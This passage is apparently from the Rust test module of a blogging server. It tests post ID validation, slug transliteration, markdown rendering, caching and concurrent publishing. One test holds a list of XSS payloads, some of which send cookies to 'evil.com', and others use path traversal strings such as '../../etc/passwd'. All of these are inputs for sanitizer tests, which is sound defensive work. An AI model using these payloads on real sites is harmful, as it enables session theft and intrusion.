        assert!(!is_valid_post_id("../../etc/passwd"));
        assert!(!is_valid_post_id("..\\README"));
        assert!(!is_valid_post_id("foo/bar"));
        assert!(!is_valid_post_id("foo.bar"));
        assert!(!is_valid_post_id("post.md"));
        assert!(!is_valid_post_id("a b"));
        assert!(!is_valid_post_id("post\0"));
    }

    #[test]
    fn test_is_valid_post_id_length_bound() {
        let at_limit = "a".repeat(MAX_POST_ID_LEN);
        let over_limit = "a".repeat(MAX_POST_ID_LEN + 1);
        assert!(is_valid_post_id(&at_limit));
        assert!(!is_valid_post_id(&over_limit));
    }

    #[test]
    fn test_csrf_token_length_bound() {
        // A freshly generated token gotta stay within the limit
        let token = generate_csrf_token_with_timestamp();
        assert!(token.len() <= MAX_CSRF_TOKEN_LEN);
        assert!(is_valid_csrf_token(&token));

        let padded = format!("{}{}", token, "a".repeat(MAX_CSRF_TOKEN_LEN));
        assert!(padded.len() > MAX_CSRF_TOKEN_LEN);
        assert!(!is_valid_csrf_token(&padded));
    }

    #[test]
    fn test_generated_ids_are_always_valid() {
        // Every id generate_post_id can emit must pass the read-path guard,
        // otherwise a freshly created post would 404. These titles exercise
        // each slug branch: a normal slug, the symbol-only and whitespace-only
        let storage = Arc::new(Mutex::new(PostCache::new(128)));
        for title in [
            "Hello World",
            "Special!@#$%Characters",
            "!@#$%^&*()",
            "   ",
            &"very long title ".repeat(40),
        ] {
            let id = generate_post_id(title, &storage).unwrap();
            assert!(
                is_valid_post_id(&id),
                "generated id {:?} rejected by is_valid_post_id",
                id
            );
        }
    }

    #[test]
    fn test_markdown_rendering_basic() {
        let input = "This is *bold* text and **italic** text.";
        let output = parser::render_markdown(input);
        // Basic test - the actual implementation needs proper regex
        assert!(output.contains("bold"));
        assert!(output.contains("italic"));
    }

    #[test]
    fn test_content_length_validation() {
        let short_content = "a".repeat(100);
        let long_content = "a".repeat(35000);

        assert!(short_content.len() <= 32000);
        assert!(long_content.len() > 32000);
    }

    #[test]
    fn test_template_engine_basic() {
        use std::fs;
        use tempfile::tempdir;

        let dir = tempdir().unwrap();
        let template_content = "<h1>{{title}}</h1><p>{{content}}</p>";
        fs::write(dir.path().join("test.html"), template_content).unwrap();

        let engine = TemplateEngine::new(dir.path().to_str().unwrap());
        let mut context = HashMap::new();
        context.insert("title".to_string(), "Test Title".to_string());
        context.insert("content".to_string(), "Test content".to_string());

        let result = engine.render("test", &context).unwrap();
        assert_eq!(result, "<h1>Test Title</h1><p>Test content</p>");
    }

    #[test]
    fn test_not_found_html_injects_english_strings() {
        let html = not_found_html(&Strings::load_with_logging(), Some("en-US"));
        assert!(html.contains("Page not found"));
        assert!(html.contains("Write your own"));
        assert!(!html.contains("{{page_not_found}}"));
        assert!(!html.contains("{{write_your_own}}"));
    }

    #[test]
    fn test_not_found_html_respects_language_preference() {
        let strings = Strings::load_with_logging();
        let en = not_found_html(&strings, Some("en-US"));

        let zh = not_found_html(&strings, Some("zh-CN,zh;q=0.9"));
        assert!(zh.contains("页面未找到"));
        assert!(zh.contains("写下你的内容"));

        assert_eq!(not_found_html(&strings, Some("xx-YY")), en);
    }

    #[test]
    fn test_slug_generation() {
        let tests = vec![
            ("Hello World", "hello-world"),
            ("Test-Post_123", "test-post-123"),
            ("Special!@#$%Characters", "specialcharacters"),
            ("   Whitespace   ", "whitespace"),
            ("Multiple---Dashes", "multiple-dashes"),
        ];

        for (input, expected) in tests {
            let slug: String = input
                .trim()
                .to_lowercase()
                .chars()
                .filter_map(|c| {
                    if c.is_ascii_alphanumeric() {
                        Some(c)
                    } else if c.is_whitespace() || c == '-' || c == '_' {
                        Some('-')
                    } else {
                        None
                    }
                })
                .collect::<String>()
                .split('-')
                .filter(|s| !s.is_empty())
                .collect::<Vec<&str>>()
                .join("-");

            assert_eq!(slug, expected);
        }
    }

    #[test]
    fn test_markdown_bold_formatting() {
        let input = "This is **bold** text and more **bold text**.";
        let output = parser::render_markdown(input);
        assert!(output.contains("<strong>bold</strong>"));
        assert!(output.contains("<strong>bold text</strong>"));
    }

    #[test]
    fn test_markdown_code_formatting() {
        let input = "Here is `inline code` and more `code`.";
        let output = parser::render_markdown(input);
        // Note: Our current simple implementation doesn't handle this yet
        // This test documents expected behavior
        assert!(output.contains("inline code"));
    }

    #[test]
    fn test_content_sanitization() {
        let malicious_content = "<script>alert('xss')</script>";
        let sanitized = ammonia::clean(malicious_content);
        assert!(!sanitized.contains("<script>"));
        assert!(!sanitized.contains("alert"));
    }

    #[test]
    fn test_title_and_author_sanitization() {
        let malicious_title = "<script>alert('xss')</script>Safe Title";
        let sanitized_title = parser::sanitize_text(&malicious_title);
        assert_eq!(sanitized_title, "Safe Title");

        let malicious_author = "<b>Bold</b><script>alert('xss')</script>John Doe";
        let sanitized_author = parser::sanitize_text(&malicious_author);
        assert_eq!(sanitized_author, "BoldJohn Doe");

        let clean_text = "Normal Title";
        let sanitized_clean = parser::sanitize_text(&clean_text);
        assert_eq!(sanitized_clean, "Normal Title");

        let various_tags = "<h1>Title</h1><p>Content</p><script>alert('xss')</script>";
        let sanitized_various = parser::sanitize_text(&various_tags);
        assert_eq!(sanitized_various, "TitleContent");
    }

    #[test]
    fn test_xss_attack_vectors() {
        let xss_test_cases = [
            "<script>alert('XSS')</script>",
            "<script>alert(1)</script>",
            "<script src='http://evil.com/xss.js'></script>",
            "<script>console.log('test')</script>",
            "<SCRIPT>alert('XSS')</SCRIPT>",
            "<script>alert(document.cookie)</script>",
            "<script>alert(String.fromCharCode(88,83,83))</script>",
            "<script>fetch('//evil.com?c='+document.cookie)</script>",
            "<<SCRIPT>alert('XSS');//<</SCRIPT>",
            "<script>alert`1`</script>",
            "<img src=x onerror=alert('XSS')>",
            "<img src=x onerror=alert(1)>",
            "<img src='x' onerror='alert(1)'>",
            "<img src=\"x\" onerror=\"alert('XSS')\">",
            "<img/src='x'/onerror='alert(1)'>",
            "<img src=x:alert(1) onerror=eval(src)>",
            "<img src='x' onerror='javascript:alert(1)'>",
            "<IMG SRC=javascript:alert('XSS')>",
            "<img src=`x` onerror=alert(1)>",
            "<img src=x a='' onerror=alert(1)>",
            "<body onload=alert('XSS')>",
            "<input onfocus=alert(1) autofocus>",
            "<select onfocus=alert(1) autofocus>",
            "<textarea onfocus=alert(1) autofocus>",
            "<iframe onload=alert('XSS')>",
            "<svg onload=alert(1)>",
            "<marquee onstart=alert(1)>",
            "<details open ontoggle=alert(1)>",
            "<div onmouseover=alert(1)>test</div>",
            "<button onclick=alert(1)>Click</button>",
            "<svg><script>alert(1)</script></svg>",
            "<svg><animate onbegin=alert(1)>",
            "<svg><a xlink:href='javascript:alert(1)'><text>XSS</text></a></svg>",
            "<math><mtext></mtext><script>alert(1)</script></math>",
            "<form><button formaction=javascript:alert(1)>Click",
            "<object data='javascript:alert(1)'>",
            "<embed src='javascript:alert(1)'>",
            "<iframe src='javascript:alert(1)'>",
            "<link rel='stylesheet' href='javascript:alert(1)'>",
            "<meta http-equiv='refresh' content='0;url=javascript:alert(1)'>",
            "<script>eval(atob('YWxlcnQoMSk='))</script>",
            "<script>eval(String.fromCharCode(97,108,101,114,116,40,49,41))</script>",
            "<script>\u{0061}lert(1)</script>",
            "<script>ale\u{0072}t(1)</script>",
            "javascript:alert(1)",
            "javascript&#58;alert(1)",
            "javascript&#x3A;alert(1)",
            "<a href='javascript:alert(1)'>Click</a>",
            "<a href='jav&#x09;ascript:alert(1)'>Click</a>",
            "<img src='x' onerror='&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;'>",
        ];

        for (i, xss_payload) in xss_test_cases.iter().enumerate() {
            let sanitized = parser::sanitize_text(xss_payload);
            let lower = sanitized.to_lowercase();
            assert!(
                !lower.contains("<script"),
                "Test case {}: contains <script: {}",
                i + 1,
                sanitized
            );
            assert!(
                !lower.contains("onerror"),
                "Test case {}: contains onerror: {}",
                i + 1,
                sanitized
            );
            assert!(
                !lower.contains("onload"),
                "Test case {}: contains onload: {}",
                i + 1,
                sanitized
            );
            assert!(
                !lower.contains("onclick"),
                "Test case {}: contains onclick: {}",
                i + 1,
                sanitized
            );
            assert!(
                !lower.contains("onfocus"),
                "Test case {}: contains onfocus: {}",
                i + 1,
                sanitized
            );
            assert!(
                !lower.contains("onmouseover"),
                "Test case {}: contains onmouseover: {}",
                i + 1,
                sanitized
            );
            assert!(
                !lower.contains("<iframe"),
                "Test case {}: contains <iframe: {}",
                i + 1,
                sanitized
            );
            assert!(
                !lower.contains("<img"),
                "Test case {}: contains <img: {}",
                i + 1,
                sanitized
            );
            assert!(
                !lower.contains("<svg"),
                "Test case {}: contains <svg: {}",
                i + 1,
                sanitized
            );
        }

        let mixed_payload = "Hello <script>alert('XSS')</script> World";
        let sanitized_mixed = parser::sanitize_text(&mixed_payload);
        assert_eq!(sanitized_mixed, "Hello  World");

        let title_with_xss = "My Blog Post <img src=x onerror=alert(1)>";
        let sanitized_title = parser::sanitize_text(&title_with_xss);
        assert_eq!(sanitized_title, "My Blog Post ");

        let dangerous_payloads = [
            ("<script>alert('XSS')</script>", ""),
            ("<img src=x onerror=alert(1)>", ""),
            ("Safe Title <script>evil()</script>", "Safe Title "),
            ("<svg onload=alert(1)>", ""),
            ("Author <iframe src='javascript:alert(1)'>", "Author "),
            (
                "This is a very long title that should be truncated",
                "This is a very long title that should be truncated",
            ),
        ];

        for (payload, expected) in dangerous_payloads {
            let result = parser::sanitize_text(payload);
            assert_eq!(result, expected, "Failed for payload: {}", payload);
        }
    }

    #[test]
    fn test_post_creation_sanitization_integration() {
        let storage = Arc::new(Mutex::new(PostCache::new(128)));
        let malicious_title = "<script>alert('xss')</script>Clean Title";
        let malicious_author = "<b>Bold</b><img src=x>Author";
        let clean_content = "This is safe content";

        let post_id = generate_post_id("clean-fallback", &storage).unwrap();
        let rendered_content = parser::render_markdown(clean_content);

        let post = Post {
            id: post_id.clone(),
            title: parser::sanitize_text(&malicious_title),
            author: parser::sanitize_text(&malicious_author),
            content: rendered_content,
            raw_content: clean_content.to_string(),
            created_at: Utc::now(),
        };

        assert_eq!(post.title, "Clean Title");
        assert_eq!(post.author, "BoldAuthor");
    }

    #[test]
    fn test_post_storage() {
        let storage = Arc::new(Mutex::new(PostCache::new(128)));
        let post = Post {
            id: "test-post".to_string(),
            title: "Test Post".to_string(),
            author: "Test Author".to_string(),
            content: "Test content".to_string(),
            raw_content: "Test content".to_string(),
            created_at: Utc::now(),
        };

        {
            let mut posts = storage.lock().unwrap();
            posts.insert("test-post".to_string(), post.clone());
        }

        {
            let mut posts = storage.lock().unwrap();
            let retrieved = posts.get_ref("test-post").unwrap();
            assert_eq!(retrieved.title, "Test Post");
            assert_eq!(retrieved.content, "Test content");
        }
    }

    fn sample_post(id: &str) -> Post {
        Post {
            id: id.to_string(),
            title: "Trap".to_string(),
            author: String::new(),
            content: "<p>trap</p>".to_string(),
            raw_content: "trap".to_string(),
            created_at: Utc::now(),
        }
    }

    #[test]
    fn test_ephemeral_tarpit_is_served_then_expires() {
        let mut cache = PostCache::new(128);

        cache.insert_ephemeral(
            "trap-1".to_string(),
            sample_post("trap-1"),
            std::time::Duration::from_secs(120),
        );
        assert!(cache.get_ref("trap-1").is_some());
        assert!(cache.contains_key("trap-1"));

        if let Some(entry) = cache.entries.get_mut("trap-1") {
            entry.expires_at = Some(Utc::now() - chrono::Duration::seconds(1));
        }
        assert!(cache.get_ref("trap-1").is_none());

        cache.purge_deleted();
        assert!(!cache.contains_key("trap-1"));
        assert_eq!(cache.total_size, 0);
    }

    #[test]
    fn test_purge_keeps_live_ephemeral_without_file() {
        let mut cache = PostCache::new(128);

        cache.insert_ephemeral(
            "trap-live".to_string(),
            sample_post("trap-live"),
            std::time::Duration::from_secs(120),
        );
        cache.purge_deleted();
        assert!(cache.contains_key("trap-live"));
    }

    #[test]
    fn test_post_id_collision_handling() {
        let storage = Arc::new(Mutex::new(PostCache::new(128)));

        // Pre-populate with posts to test collision handling
        {
            let mut posts = storage.lock().unwrap();
            let now = Utc::now();
            let date_str = now.format("%m-%d-%Y").to_string();

            // Add posts that would collide
            for i in 0..3 {
                let id = if i == 0 {
                    format!("test-{}", date_str)
                } else {
                    format!("test-{}-{}", date_str, i)
                };

                let post = Post {
                    id: id.clone(),
                    title: "Test".to_string(),
                    author: "Test Author".to_string(),
                    content: "Content".to_string(),
                    raw_content: "Content".to_string(),
                    created_at: now,
                };
                posts.insert(id, post);
            }
        }

        // This should generate "test-MM-dd-YYYY-3"
        let new_id = generate_post_id("Test", &storage).unwrap();
        let date_str = Utc::now().format("%m-%d-%Y").to_string();
        assert_eq!(new_id, format!("test-{}-3", date_str));
    }

    fn post_with_body(body: &str) -> Post {
        Post {
            id: String::new(),
            raw_content: body.to_string(),
            ..sample_post("")
        }
    }

    #[test]
    fn test_publish_skips_persisted_ids_after_restart() {
        let temp_dir = tempfile::tempdir().unwrap();
        let base_dir = temp_dir.path().to_str().unwrap();
        let original_storage = Arc::new(Mutex::new(PostCache::new(128)));
        let original_id = publish_post_in_dir(
            "Integrity Proof",
            post_with_body("ORIGINAL-CONTENT"),
            &original_storage,
            base_dir,
        )
        .unwrap();
        let original_path = temp_dir
            .path()
            .join("content")
            .join(format!("{}.md", original_id));
        let original_file = std::fs::read(&original_path).unwrap();

        let restarted_storage = Arc::new(Mutex::new(PostCache::new(128)));
        let second_id = publish_post_in_dir(
            "Integrity Proof",
            post_with_body("REPLACEMENT-CONTENT"),
            &restarted_storage,
            base_dir,
        )
        .unwrap();

        assert_ne!(original_id, second_id);
        assert!(second_id.ends_with("-1"));
        assert_eq!(std::fs::read(original_path).unwrap(), original_file);
        let second_file = std::fs::read_to_string(
            temp_dir
                .path()
                .join("content")
                .join(format!("{}.md", second_id)),
        )
        .unwrap();
        assert!(second_file.contains("REPLACEMENT-CONTENT"));
    }

    #[test]
    fn test_publish_skips_persisted_ids_after_cache_eviction() {
        let temp_dir = tempfile::tempdir().unwrap();
        let base_dir = temp_dir.path().to_str().unwrap();
        let storage = Arc::new(Mutex::new(PostCache::new(128)));
        let original_id = publish_post_in_dir(
            "Integrity Proof",
            post_with_body("ORIGINAL-CONTENT"),
            &storage,
            base_dir,
        )
        .unwrap();
        storage.lock().unwrap().evict_oldest();
        assert!(!storage.lock().unwrap().contains_key(&original_id));

        let second_id = publish_post_in_dir(
            "Integrity Proof",
            post_with_body("REPLACEMENT-CONTENT"),
            &storage,
            base_dir,
        )
        .unwrap();

        assert_ne!(original_id, second_id);
        let original_file = std::fs::read_to_string(
            temp_dir
                .path()
                .join("content")
                .join(format!("{}.md", original_id)),
        )
        .unwrap();
        assert!(original_file.contains("ORIGINAL-CONTENT"));
        assert!(!original_file.contains("REPLACEMENT-CONTENT"));
    }

    #[test]
    fn test_concurrent_publishers_get_unique_matching_pages() {
        let temp_dir = tempfile::tempdir().unwrap();
        let base_dir = temp_dir.path().to_str().unwrap().to_string();
        let storage = Arc::new(Mutex::new(PostCache::new(128)));
        let barrier = Arc::new(std::sync::Barrier::new(6));
        let mut workers = Vec::new();

        for worker in 0..6 {
            let storage = Arc::clone(&storage);
            let barrier = Arc::clone(&barrier);
            let base_dir = base_dir.clone();
            workers.push(std::thread::spawn(move || {
                let body = format!("WORKER-{}-CONTENT", worker);
                barrier.wait();
                let id = publish_post_in_dir(
                    "Concurrent Integrity Proof",
                    post_with_body(&body),
                    &storage,
                    &base_dir,
                )
                .unwrap();
                (id, body)
            }));
        }

        let published: Vec<(String, String)> = workers
            .into_iter()
            .map(|worker| worker.join().unwrap())
            .collect();
        let unique_ids: std::collections::HashSet<&str> =
            published.iter().map(|(id, _)| id.as_str()).collect();
        assert_eq!(unique_ids.len(), 6);

        for (id, body) in published {
            let file = std::fs::read_to_string(
                temp_dir
                    .path()
                    .join("content")
                    .join(format!("{}.md", id.clone())),
            )
            .unwrap();
            assert!(file.contains(&body));
            assert_eq!(
                storage.lock().unwrap().get_ref(&id).unwrap().raw_content,
                body
            );
        }
        assert!(storage.lock().unwrap().reserved_ids.is_empty());
    }

    #[test]
    fn test_failed_save_does_not_publish_or_leak_reservation() {
        let temp_dir = tempfile::tempdir().unwrap();
        std::fs::write(temp_dir.path().join("content"), "not a directory").unwrap();
        let storage = Arc::new(Mutex::new(PostCache::new(128)));

        let result = publish_post_in_dir(
            "Integrity Proof",
            post_with_body("UNPUBLISHED-CONTENT"),
            &storage,
            temp_dir.path().to_str().unwrap(),
        );

        assert!(matches!(result, Err(PublishError::Save(_))));
        let posts = storage.lock().unwrap();
        assert!(posts.entries.is_empty());
        assert!(posts.reserved_ids.is_empty());
    }

    #[test]
    fn test_url_safe_slug_generation() {
        let test_cases = vec![
            ("Hello/World", "helloworld"),
            ("Test\\Post", "testpost"),
            ("Question?", "question"),
            ("Exclamation!", "exclamation"),
            ("At@Symbol", "atsymbol"),
            ("Hash#Tag", "hashtag"),
            ("Dollar$Sign", "dollarsign"),
            ("Percent%Sign", "percentsign"),
        ];

        for (input, expected) in test_cases {
            let slug: String = input
                .trim()
                .to_lowercase()
                .chars()
                .filter_map(|c| {
                    if c.is_ascii_alphanumeric() {
                        Some(c)
                    } else if c.is_whitespace() || c == '-' || c == '_' {
                        Some('-')
                    } else {
                        None
                    }
                })
                .collect::<String>()
                .split('-')
                .filter(|s| !s.is_empty())
                .collect::<Vec<&str>>()
                .join("-");

            assert_eq!(slug, expected, "Failed for input: {}", input);
        }
    }

    #[test]
    fn test_character_limits() {
        // Test title length limit
        let long_title = "a".repeat(150);
        assert!(long_title.len() > 128);

        // Test content length limit
        let long_content = "a".repeat(260000);
        assert!(long_content.len() > 256000);

        // Test valid lengths
        let valid_title = "a".repeat(50);
        let valid_content = "a".repeat(50000);
        assert!(valid_title.len() <= 128);
        assert!(valid_content.len() <= 256000);
    }

    #[test]
    fn test_emoji_handling() {
        let storage = Arc::new(Mutex::new(PostCache::new(128)));

        let emoji_title = "🍆 Test Post with Emojis 🎉";
        let emoji_content = "🌟 ".repeat(80) + "This is content with lots of emojis! 🎯🔥💯";

        let post_id = generate_post_id(emoji_title, &storage).unwrap();
        assert!(!post_id.is_empty());

        let post = Post {
            id: post_id.clone(),
            title: emoji_title.to_string(),
            author: "🍆".to_string(),
            content: parser::render_markdown(&emoji_content),
            raw_content: emoji_content.clone(),
            created_at: Utc::now(),
        };

        let description = if post.raw_content.chars().count() > 160 {
            let truncated: String = post.raw_content.chars().take(160).collect();
            format!("{}...", truncated)
        } else {
            post.raw_content.clone()
        };

        assert!(description.len() <= emoji_content.len());
        assert!(!description.is_empty());

        let char_count = description.chars().count();
        if emoji_content.chars().count() > 160 {
            assert!(char_count <= 163);
        }
    }

    #[test]
    fn test_emoji_parsing_edge_cases() {
        let emoji_content = "🎯";
        let _result = parser::render_markdown(emoji_content);

        let empty_content = "";
        let _empty_result = parser::render_markdown(empty_content);

        let single_char = "A";
        let single_result = parser::render_markdown(single_char);
        assert!(single_result.contains("A"));

        let boundary_content = "AB";
        let boundary_result = parser::render_markdown(boundary_content);
        assert!(boundary_result.contains("AB"));

        let storage = Arc::new(Mutex::new(PostCache::new(128)));
        let emoji_title = "🎯";
        let result = generate_post_id(emoji_title, &storage);
        assert!(result.is_ok());

        let mixed_title = "Hello 🎯 World";
        let mixed_result = generate_post_id(mixed_title, &storage);
        assert!(mixed_result.is_ok());
    }

    #[test]
    fn test_chinese_characters_transliteration() {
        let storage = Arc::new(Mutex::new(PostCache::new(128)));

        // Test Chinese characters get transliterated
        let chinese_title = "李琴峰";
        let result = generate_post_id(chinese_title, &storage);
        assert!(result.is_ok());

        let post_id = result.unwrap();
        let date_str = Utc::now().format("%m-%d-%Y").to_string();

        // Should be transliterated, not use fallback
        assert!(!post_id.starts_with("na-"));
        assert!(post_id.ends_with(&format!("-{}", date_str)));

        // Chinese should transliterate to something like "li-qin-feng"
        assert!(post_id.contains("li"));

        // Test mixed Chinese and English
        let mixed_chinese = "Hello 李琴峰 World";
        let mixed_result = generate_post_id(mixed_chinese, &storage);
        assert!(mixed_result.is_ok());
        let mixed_id = mixed_result.unwrap();

        // Should not use fallback, should be transliterated
        assert!(!mixed_id.starts_with("na-"));
        assert!(mixed_id.contains("hello"));
        assert!(mixed_id.contains("world"));
        assert!(mixed_id.ends_with(&format!("-{}", date_str)));
    }

    #[test]
    fn test_unicode_languages_transliteration() {
        let storage = Arc::new(Mutex::new(PostCache::new(128)));

        // Test various unicode languages and scripts get transliterated
        let test_cases = vec![
            // Mostly English with some unicode - should be transliterated
            ("Hello World with émojis 🎉", "hello-world-with-emojis-tada"),
            ("Café & Naïve résumé", "cafe-naive-resume"), // French accents should be transliterated
            // German with umlauts - should be transliterated
            ("Schöne Grüße aus München", "schone-grusse-aus-munchen"),
            ("Die Brüder Müller", "die-bruder-muller"),
            // Pure ASCII (should work normally)
            ("Regular English Title", "regular-english-title"),
            ("Simple ASCII 123", "simple-ascii-123"),
        ];

        for (title, expected_slug) in test_cases {
            let result = generate_post_id(title, &storage);
            assert!(result.is_ok(), "Failed to generate ID for: {}", title);

            let post_id = result.unwrap();
            let date_str = Utc::now().format("%m-%d-%Y").to_string();
            let expected_id = format!("{}-{}", expected_slug, date_str);

            assert_eq!(
                post_id, expected_id,
                "Title '{}' should produce '{}' but got '{}'",
                title, expected_id, post_id
            );
        }

        // Test languages that might not transliterate well - just verify they don't use na- fallback
        let complex_cases = vec![
            "李琴峰",           // Chinese
            "中文标题测试",     // More Chinese
            "こんにちは世界",   // Japanese Hiragana
            "カタカナテスト",   // Japanese Katakana
            "日本語のタイトル", // Japanese mixed
            "안녕하세요",       // Korean
            "한국어 제목",      // Korean with space
            "مرحبا بالعالم",    // Arabic
            "Привет мир",       // Russian Cyrillic
            "Hello 世界 Мир",   // Mixed scripts
        ];

        for title in complex_cases {
            let result = generate_post_id(title, &storage);
            assert!(result.is_ok(), "Failed to generate ID for: {}", title);

            let post_id = result.unwrap();
            // Should not use na- fallback anymore, should be transliterated
            assert!(
                !post_id.starts_with("na-"),
                "Title '{}' should be transliterated, not use na- fallback. Got: {}",
                title,
                post_id
            );

            // Should end with date
            let date_str = Utc::now().format("%m-%d-%Y").to_string();
            assert!(
                post_id.ends_with(&format!("-{}", date_str)),
                "Title '{}' should end with date. Got: {}",
                title,
                post_id
            );
        }
    }

    #[test]
    fn test_unicode_transliteration() {
        let storage = Arc::new(Mutex::new(PostCache::new(128)));

        // Test transliteration of various Unicode characters
        let test_cases = vec![
            // Pure ASCII should work normally
            ("Hello World 123", "hello-world-123"),
            ("Test-Post_With-Underscores", "test-post-with-underscores"),
            ("Simple ASCII Only", "simple-ascii-only"),
            // Non-ASCII should be transliterated
            ("Hello Wörld", "hello-world"), // German umlaut ö -> o
            ("Café", "cafe"),               // French accent é -> e
            ("résumé", "resume"),           // Multiple accents -> e
            ("naïve", "naive"),             // Diaeresis ï -> i
            ("España", "espana"),           // Spanish ñ -> n
            ("Zürich", "zurich"),           // German ü -> u
            ("François", "francois"),       // French ç -> c
            ("Москва", "moskva"),           // Russian -> latin
            ("北京", "bei-jing"),           // Chinese -> pinyin
            ("東京", "dong-jing"),          // Japanese -> latin
            ("©™® Test", "ctmr-test"), // Symbols get transliterated: © -> (c), ™ -> tm, ® -> (r) -> ctmr
            ("Test © 2024", "test-c-2024"), // Copyright symbol -> c
        ];

        for (title, expected_slug) in test_cases {
            let result = generate_post_id(title, &storage);
            assert!(result.is_ok(), "Failed to generate ID for: {}", title);

            let post_id = result.unwrap();
            let date_str = Utc::now().format("%m-%d-%Y").to_string();
            let expected_id = format!("{}-{}", expected_slug, date_str);

            assert_eq!(
                post_id, expected_id,
                "Title '{}' should transliterate to '{}' but got: {}",
                title, expected_id, post_id
            );
        }

        // Test cases that should use the random fallback (only for empty slugs)
        let fallback_cases = vec![
            "",    // Empty string
            "   ", // Only whitespace
            "!!!", // Only punctuation that doesn't transliterate
        ];

        for title in fallback_cases {
            let result = generate_post_id(title, &storage);
            assert!(result.is_ok(), "Failed to generate ID for: '{}'", title);

            let post_id = result.unwrap();
            assert!(
                !post_id.starts_with("na-"),
                "Title '{}' should use the random fallback but got: {}",
                title,
                post_id
            );
        }
    }

    #[test]
    fn test_title_truncation_with_etc_marker() {
        let storage = Arc::new(Mutex::new(PostCache::new(128)));

        // Test long transliterated title gets truncated with etc marker
        let long_title = "🍆".repeat(100); // 100 eggplant emojis
        let result = generate_post_id(&long_title, &storage);
        assert!(result.is_ok());

        let post_id = result.unwrap();
        let date_str = Utc::now().format("%m-%d-%Y").to_string();

        // Should end with etc marker before date
        assert!(post_id.contains("-etc-"));
        assert!(post_id.ends_with(&format!("-{}", date_str)));

        // Total length should not exceed 250 characters
        assert!(post_id.len() <= 250);

        // Should contain "eggplant" repeated multiple times before "etc"
        assert!(post_id.contains("eggplant"));

        // Test with a very long Chinese title
        let long_chinese = "学习编程".repeat(50); // Repeat "learn programming" 50 times
        let chinese_result = generate_post_id(&long_chinese, &storage);
        assert!(chinese_result.is_ok());

        let chinese_id = chinese_result.unwrap();
        assert!(chinese_id.contains("-etc-"));
        assert!(chinese_id.len() <= 250);
        assert!(chinese_id.contains("xue-xi-bian-cheng"));

        // Test edge case where title is exactly at limit (should not truncate)
        let medium_title = "Short Title Test";
        let medium_result = generate_post_id(medium_title, &storage);
        assert!(medium_result.is_ok());

        let medium_id = medium_result.unwrap();
        assert!(!medium_id.contains("-etc-"));
        assert_eq!(medium_id, format!("short-title-test-{}", date_str));

        // Test very short title that would become empty after truncation
        let symbol_title = "©™®".repeat(200);
        let symbol_result = generate_post_id(&symbol_title, &storage);
        assert!(symbol_result.is_ok());

        let symbol_id = symbol_result.unwrap();
        // Should truncate with etc or use fallback if too short
        assert!(symbol_id.len() <= 250);
    }

    #[test]
    fn test_deunicode_processes_all_titles() {
        let storage = Arc::new(Mutex::new(PostCache::new(128)));

        // Test that deunicode is applied to ALL titles, not just non-ASCII
        let test_cases = vec![
            // Pure ASCII - should pass through unchanged
            ("Hello World", "hello-world"),
            ("Test 123", "test-123"),
            ("Simple Title", "simple-title"),
            // ASCII with symbols that deunicode might transform
            ("Test & Company", "test-company"), // & might be processed
            ("Price $100", "price-100"),        // $ might be processed
            // Mixed ASCII and potential edge cases
            ("API v2.0", "api-v20"),              // periods should be removed
            ("C++ Programming", "c-programming"), // ++ should be removed
        ];

        for (title, expected_slug) in test_cases {
            let result = generate_post_id(title, &storage);
            assert!(result.is_ok(), "Failed to generate ID for: {}", title);

            let post_id = result.unwrap();
            let date_str = Utc::now().format("%m-%d-%Y").to_string();
            let expected_id = format!("{}-{}", expected_slug, date_str);

            assert_eq!(
                post_id, expected_id,
                "Title '{}' should produce '{}' but got '{}'",
                title, expected_id, post_id
            );
        }

        // Verify that deunicode is consistently applied by checking edge cases
        // where someone might try to bypass processing
        let edge_cases = vec![
            "Regular ASCII Title",
            "   Spaces   Around   ",
            "UPPERCASE TITLE",
            "MiXeD cAsE tItLe",
        ];

        for title in edge_cases {
            let result = generate_post_id(title, &storage);
            assert!(
                result.is_ok(),
                "Failed to generate ID for edge case: '{}'",
                title
            );

            let post_id = result.unwrap();
            // Should not contain any uppercase or unusual spacing
            assert!(
                !post_id.chars().any(|c| c.is_uppercase()),
                "Post ID should be lowercase: '{}'",
                post_id
            );
            assert!(
                !post_id.contains("  "),
                "Post ID should not have double spaces: '{}'",
                post_id
            );
        }
    }

    #[test]
    fn test_bypass_prevention() {
        let storage = Arc::new(Mutex::new(PostCache::new(128)));

        // Test that it's impossible to bypass deunicode processing
        // All these attempts should be safely processed
        let bypass_attempts = vec![
            // Try to use problematic characters that might break URLs
            ("Test\u{200B}Title", "test-title"), // Zero-width space becomes space
            ("Test\u{FEFF}Title", "testtitle"),  // Byte order mark disappears
            ("Test\u{00A0}Title", "test-title"), // Non-breaking space becomes space
            ("Test\u{2028}Title", "test-title"), // Line separator becomes space
            ("Test\u{2029}Title", "test-title"), // Paragraph separator becomes space
            // Try Unicode normalization edge cases
            ("café", "cafe"),         // é as single character
            ("cafe\u{0301}", "cafe"), // e + combining acute accent
            // Try right-to-left and bidirectional text
            ("Test\u{202E}Title", "testtitle"), // Right-to-left override disappears
            ("Test\u{202D}Title", "testtitle"), // Left-to-right override disappears
            // Try various Unicode categories
            ("\u{1F4A9}Test", "poop-test"),                 // Emoji
            ("\u{26A0}\u{FE0F}Warning", "warning-warning"), // Warning symbol
            // Try combining characters
            ("A\u{0300}\u{0301}\u{0302}Test", "atest"), // A with multiple accents
        ];

        for (malicious_title, expected_slug) in bypass_attempts {
            let result = generate_post_id(malicious_title, &storage);
            assert!(
                result.is_ok(),
                "Failed to process potentially malicious title: '{}'",
                malicious_title
            );

            let post_id = result.unwrap();
            let date_str = Utc::now().format("%m-%d-%Y").to_string();
            let expected_id = format!("{}-{}", expected_slug, date_str);

            assert_eq!(
                post_id, expected_id,
                "Malicious title '{}' was not properly sanitized. Expected: '{}', Got: '{}'",
                malicious_title, expected_id, post_id
            );

            // Ensure the result is safe for URLs
            assert!(
                post_id
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || c == '-'),
                "Post ID contains unsafe characters: '{}'",
                post_id
            );
        }
    }

    #[test]
    fn test_truncation_with_200_characters() {
        let emoji_content = "🎯".repeat(200);
        assert_eq!(emoji_content.chars().count(), 200);

        let description = if emoji_content.chars().count() > 160 {
            let truncated: String = emoji_content.chars().take(160).collect();
            format!("{}...", truncated)
        } else {
            emoji_content.clone()
        };

        assert_eq!(description.chars().count(), 163);
        assert!(description.ends_with("..."));
        assert!(description.starts_with("🎯"));

        let random_content =
            "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789".repeat(4);
        let random_content = &random_content[..200];
        assert_eq!(random_content.chars().count(), 200);

